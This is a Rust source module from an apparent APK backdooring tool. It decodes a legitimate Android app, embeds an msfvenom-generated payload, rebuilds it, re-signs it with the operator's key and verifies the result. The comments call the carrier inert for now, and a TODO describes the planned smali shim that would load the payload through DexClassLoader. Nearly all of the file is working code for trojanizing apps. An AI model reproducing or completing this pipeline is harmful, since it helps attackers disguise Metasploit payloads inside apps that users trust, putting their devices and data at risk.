//! Apktool route: injects the msfvenom artifact into an existing APK.
//!
//! The pipeline is decode -> inject -> rebuild -> align -> sign -> verify. Every
//! step states its post-condition, because a carrier that only looks right is
//! worse than one that fails loudly.
//!
//! The carrier is deliberately inert: the payload is embedded and signed, but
//! nothing loads it. The smali shim that would do it is phase 2b.

use std::ffi::OsString;
use std::path::{Path, PathBuf};

use serde_json::{json, Value};

use crate::apk::{self, KeystoreRef};
use crate::config::RunContext;
use crate::error::FatratError;
use crate::exec;
use crate::flutter;
use crate::msfvenom::{self, Artifact};
use crate::spec::{PayloadSpec, RouteId};
use crate::tools;
use crate::verify::{self, ArtifactKind};

pub const DEP: &str = "apktool";
pub const MANIFEST: &str = "AndroidManifest.xml";
pub const META: &str = "apktool.yml";
pub const INERT_NOTE: &str = "the payload is embedded and signed but nothing loads it: the smali shim is phase 2b, so this artifact proves packaging, signature and alignment only; the original signature of the input, if any, is replaced by ours";

/// What the pipeline learned from the input APK before touching any tool.
#[derive(Clone, Copy, Debug)]
pub struct InputInfo {
    pub entries: usize,
    pub signed_v2_or_v3: bool,
}

/// What the decoded application declares about itself.
#[derive(Clone, Debug)]
pub struct Target {
    pub package: String,
    pub min_sdk: Option<u32>,
    pub target_sdk: Option<u32>,
}

impl Artifact {
    /// The apktool carrier never runs the payload, so the artifact JSON has to
    /// say so instead of letting it look like a live carrier.
    pub fn to_inert_json(&self) -> Value {
        let mut value = self.to_json();
        value["artifact"]["inert"] = json!(true);
        value["artifact"]["note"] = json!(INERT_NOTE);
        value
    }
}

/// Pre-condition: the input is a single base APK.
///
/// Split APKs are refused: apktool rebuilds one APK, and a split set needs
/// every split rebuilt and re-signed together.
pub fn validate_input(_ctx: &RunContext, apk: &Path) -> Result<InputInfo, FatratError> {
    if !apk.is_file() {
        return Err(spec(
            "/input",
            &apk.display().to_string(),
            "the input APK does not exist",
        ));
    }
    if apk
        .file_name()
        .and_then(|n| n.to_str())
        .is_some_and(|n| n.starts_with('-'))
    {
        return Err(spec(
            "/input",
            &apk.display().to_string(),
            "a leading dash would be read as an option by apktool",
        ));
    }
    verify::verify_artifact(apk, ArtifactKind::Zip)?;
    let data = std::fs::read(apk)?;
    let names = zip_entries(&data);
    if !names.iter().any(|name| name == MANIFEST) {
        return Err(FatratError::VerificationFailed {
            artifact: apk.display().to_string(),
            expected: format!("an APK with a {MANIFEST} entry"),
            found: format!("{} ZIP entries without a manifest", names.len()),
        });
    }
    let code = names.iter().any(|name| {
        name == "classes.dex" || (name.starts_with("classes") && name.ends_with(".dex"))
    });
    let split_entries: Vec<&str> = names
        .iter()
        .filter(|name| name.starts_with("split_") || name.contains("/split_"))
        .map(String::as_str)
        .collect();
    let siblings = sibling_splits(apk);
    let mut because: Vec<String> = Vec::new();
    if !code {
        because.push("no classes.dex in the archive".into());
    }
    if !split_entries.is_empty() {
        because.push(format!("split entries: {}", split_entries.join(", ")));
    }
    if !siblings.is_empty() {
        because.push(format!("split APKs next to it: {}", siblings.join(", ")));
    }
    if !because.is_empty() {
        return Err(spec(
            "/input",
            &apk.display().to_string(),
            &format!(
                "split APKs are not supported by the apktool route ({}); provide the single base APK",
                because.join("; ")
            ),
        ));
    }
    Ok(InputInfo {
        entries: names.len(),
        signed_v2_or_v3: has_signing_block(&data),
    })
}

/// Pre-condition: the input APK was validated. Post-condition: the directory
/// holds the decoded manifest and the apktool metadata.
pub async fn decode(ctx: &RunContext, apk: &Path, out_dir: &Path) -> Result<PathBuf, FatratError> {
    let tool = tools::find(DEP)?;
    let bin = tool.resolve(ctx)?;
    std::fs::create_dir_all(out_dir)?;
    let args = vec![
        OsString::from("d"),
        OsString::from("-f"),
        OsString::from("-o"),
        out_dir.as_os_str().to_owned(),
        apk.as_os_str().to_owned(),
    ];
    flutter::run_wrapped(ctx, tool, &bin, &[], None, &args).await?;
    for required in [MANIFEST, META] {
        if !out_dir.join(required).is_file() {
            return Err(FatratError::VerificationFailed {
                artifact: out_dir.display().to_string(),
                expected: format!("{required} in the decoded application"),
                found: "missing".into(),
            });
        }
    }
    Ok(out_dir.to_path_buf())
}

/// Copies the payload into `assets/payload` of the decoded application.
///
/// Post-condition: the asset exists with the same bytes as the payload.
pub fn inject(decoded: &Path, payload: &Path) -> Result<PathBuf, FatratError> {
    let name = payload
        .file_name()
        .and_then(|n| n.to_str())
        .filter(|n| !n.is_empty() && !n.contains(['/', '\\']))
        .ok_or_else(|| FatratError::Tool("payload jar has no usable file name".into()))?;
    let dir = decoded.join(flutter::PAYLOAD_ASSET_DIR);
    std::fs::create_dir_all(&dir)?;
    let target = dir.join(name);
    std::fs::copy(payload, &target)?;
    // TODO(fase 2b): the smali shim that copies the asset out and loads its
    // classes.dex with a DexClassLoader goes here. It is deliberately absent:
    // the carrier is built and signed, but inert.
    Ok(target)
}

/// Pre-condition: the decoded application holds the payload. Post-condition:
/// the rebuilt file is a ZIP.
pub async fn rebuild(
    ctx: &RunContext,
    decoded: &Path,
    out_apk: &Path,
) -> Result<PathBuf, FatratError> {
    let tool = tools::find(DEP)?;
    let bin = tool.resolve(ctx)?;
    let args = vec![
        OsString::from("b"),
        decoded.as_os_str().to_owned(),
        OsString::from("-o"),
        out_apk.as_os_str().to_owned(),
    ];
    flutter::run_wrapped(ctx, tool, &bin, &[], None, &args).await?;
    verify::verify_artifact(out_apk, ArtifactKind::Zip)?;
    Ok(out_apk.to_path_buf())
}

/// Full pipeline: the input APK comes out signed, aligned and verified.
pub async fn build(
    ctx: &RunContext,
    spec: &PayloadSpec,
    keystore: KeystoreRef,
    input_apk: &Path,
) -> Result<Artifact, FatratError> {
    if spec.route != RouteId::AndroidApkRaw {
        return Err(crate::spec::spec_error(
            "/route",
            spec.route.name(),
            "the apktool route only accepts the android_apk_raw route",
        ));
    }
    keystore.validate()?;
    let input = validate_input(ctx, input_apk)?;
    let work = ctx.tempdir.path().join("apktool");
    let decoded = decode(ctx, input_apk, &work.join("app")).await?;
    let target = read_target(&decoded)?;
    let payload = msfvenom::generate(ctx, spec, false).await?;
    inject(&decoded, &payload.path)?;
    store_payload_uncompressed(&decoded)?;
    let rebuilt = rebuild(ctx, &decoded, &work.join("unsigned.apk")).await?;
    let aligned = align(ctx, &rebuilt, &work.join("aligned.apk")).await?;
    let min_sdk = target.min_sdk.unwrap_or(flutter::MIN_SDK);
    let (signed, argv) = apk::sign_apk_min(ctx, &aligned, &keystore, min_sdk).await?;
    let verified = verify::verify_artifact(&signed, ArtifactKind::Zip)?;
    apk::check_signature(ctx, &signed, &keystore).await?;
    apk::check_alignment(ctx, &signed).await?;
    apk::check_badging_sdk(
        ctx,
        &signed,
        &target.package,
        target.min_sdk,
        target.target_sdk,
    )
    .await?;
    apk::check_payload(&signed, &payload.path)?;
    let published = publish(ctx, input_apk, &signed)?;
    tracing::debug!(
        entries = input.entries,
        signed = input.signed_v2_or_v3,
        "apktool input inspected"
    );
    Ok(Artifact {
        path: published,
        kind: ArtifactKind::Zip,
        argv,
        bytes: Some(verified.bytes),
        sha256: Some(verified.sha256),
    })
}

/// Reads the package and the SDK levels out of the decoded application.
pub fn read_target(decoded: &Path) -> Result<Target, FatratError> {
    let manifest = std::fs::read_to_string(decoded.join(MANIFEST))?;
    let package = tag_attr(&manifest, "manifest", "package").ok_or_else(|| {
        FatratError::Tool(format!(
            "{}: the decoded manifest has no package attribute",
            decoded.join(MANIFEST).display()
        ))
    })?;
    let meta = std::fs::read_to_string(decoded.join(META)).unwrap_or_default();
    let min_sdk = tag_attr(&manifest, "uses-sdk", "android:minSdkVersion")
        .and_then(|v| v.parse().ok())
        .or_else(|| yaml_value(&meta, "minSdkVersion").and_then(|v| v.parse().ok()));
    let target_sdk = tag_attr(&manifest, "uses-sdk", "android:targetSdkVersion")
        .and_then(|v| v.parse().ok())
        .or_else(|| yaml_value(&meta, "targetSdkVersion").and_then(|v| v.parse().ok()));
    Ok(Target {
        package,
        min_sdk,
        target_sdk,
    })
}

/// apktool only stores the extensions listed in `doNotCompress` uncompressed,
/// and the verifier hashes the ZIP entry without inflating it.
fn store_payload_uncompressed(decoded: &Path) -> Result<(), FatratError> {
    let path = decoded.join(META);
    let text = std::fs::read_to_string(&path)?;
    if text.lines().any(|line| line.trim() == "- jar") {
        return Ok(());
    }
    let lines: Vec<&str> = text.lines().collect();
    let mut out = String::new();
    let mut index = 0;
    let mut inserted = false;
    while index < lines.len() {
        let line = lines[index];
        out.push_str(line);
        out.push('\n');
        index += 1;
        if line.trim_end() != "doNotCompress:" {
            continue;
        }
        let mut indent = 0;
        while index < lines.len() && lines[index].trim_start().starts_with("- ") {
            indent = lines[index].len() - lines[index].trim_start().len();
            out.push_str(lines[index]);
            out.push('\n');
            index += 1;
        }
        out.push_str(&format!("{}- jar\n", " ".repeat(indent)));
        inserted = true;
    }
    if !inserted {
        out.push_str("doNotCompress:\n- jar\n");
    }
    std::fs::write(&path, out)?;
    Ok(())
}

/// The signature has to be written after the alignment, never before.
async fn align(ctx: &RunContext, apk: &Path, out: &Path) -> Result<PathBuf, FatratError> {
    let tool = tools::find("zipalign")?;
    let args = vec![
        OsString::from("-f"),
        OsString::from("-P"),
        OsString::from("16"),
        OsString::from("4"),
        apk.as_os_str().to_owned(),
        out.as_os_str().to_owned(),
    ];
    exec::run(ctx, tool, &args).await?.checked()?;
    verify::verify_artifact(out, ArtifactKind::Zip)?;
    Ok(out.to_path_buf())
}

fn publish(ctx: &RunContext, input: &Path, signed: &Path) -> Result<PathBuf, FatratError> {
    let stem = input
        .file_stem()
        .and_then(|s| s.to_str())
        .filter(|s| {
            !s.is_empty()
                && !s.contains("..")
                && !s.contains('/')
                && !s.contains('\\')
                && !s.starts_with('.')
        })
        .unwrap_or("carrier");
    let published = ctx.out_dir.join(format!("{stem}-apktool-signed.apk"));
    crate::publish::publish(signed, &published)?;
    Ok(published)
}

fn sibling_splits(apk: &Path) -> Vec<String> {
    let Some(dir) = apk.parent() else {
        return Vec::new();
    };
    let Ok(entries) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut names: Vec<String> = entries
        .filter_map(|entry| entry.ok())
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .filter(|name| name.starts_with("split") && name.ends_with(".apk"))
        .collect();
    names.sort();
    names
}

/// The APK Signing Block magic: its presence means the input was signed with
/// the v2 or the v3 scheme.
fn has_signing_block(data: &[u8]) -> bool {
    data.windows(16).any(|window| window == b"APK Sig Block 42")
}

/// Entry names of a ZIP archive, read from its central directory.
fn zip_entries(data: &[u8]) -> Vec<String> {
    let Some(eocd) = find_eocd(data) else {
        return Vec::new();
    };
    let Some(count) = u16_at(data, eocd + 10) else {
        return Vec::new();
    };
    let Some(mut at) = u32_at(data, eocd + 16) else {
        return Vec::new();
    };
    let mut names = Vec::new();
    for _ in 0..count {
        if data.get(at..at + 4) != Some(b"PK\x01\x02") {
            break;
        }
        let (Some(name_len), Some(extra), Some(comment)) = (
            u16_at(data, at + 28),
            u16_at(data, at + 30),
            u16_at(data, at + 32),
        ) else {
            break;
        };
        let Some(name) = data.get(at + 46..at + 46 + name_len) else {
            break;
        };
        names.push(String::from_utf8_lossy(name).into_owned());
        let Some(next) = (at + 46)
            .checked_add(name_len)
            .and_then(|n| n.checked_add(extra))
            .and_then(|n| n.checked_add(comment))
        else {
            break;
        };
        at = next;
    }
    names
}

fn find_eocd(data: &[u8]) -> Option<usize> {
    let last = data.len().checked_sub(22)?;
    (0..=last)
        .rev()
        .find(|at| data.get(*at..*at + 4) == Some(b"PK\x05\x06"))
}

fn u16_at(data: &[u8], at: usize) -> Option<usize> {
    Some(u16::from_le_bytes(data.get(at..at + 2)?.try_into().ok()?) as usize)
}

fn u32_at(data: &[u8], at: usize) -> Option<usize> {
    Some(u32::from_le_bytes(data.get(at..at + 4)?.try_into().ok()?) as usize)
}

/// Value of an attribute inside a tag of the decoded manifest.
fn tag_attr(xml: &str, tag: &str, attr: &str) -> Option<String> {
    let needle = format!("<{tag}");
    let key = format!("{attr}=\"");
    let mut from = 0;
    while let Some(found) = xml.get(from..)?.find(&needle) {
        let start = from + found;
        let after = start + needle.len();
        let boundary = xml[after..].chars().next();
        if !matches!(boundary, Some(c) if c.is_whitespace() || c == '>' || c == '/') {
            from = after;
            continue;
        }
        let end = xml.get(start..)?.find('>')? + start;
        let body = &xml[start..end];
        let at = body.find(&key)? + key.len();
        let close = body.get(at..)?.find('"')? + at;
        return Some(body[at..close].to_string());
    }
    None
}

/// Value of a scalar key of the apktool metadata.
fn yaml_value(text: &str, key: &str) -> Option<String> {
    text.lines().find_map(|line| {
        let trimmed = line.trim();
        let rest = trimmed.strip_prefix(key)?.trim_start().strip_prefix(':')?;
        Some(
            rest.trim()
                .trim_matches('\'')
                .trim_matches('"')
                .trim()
                .to_string(),
        )
    })
}

fn spec(field: &str, value: &str, reason: &str) -> FatratError {
    FatratError::Spec {
        field: field.into(),
        value: value.into(),
        reason: reason.into(),
    }
}
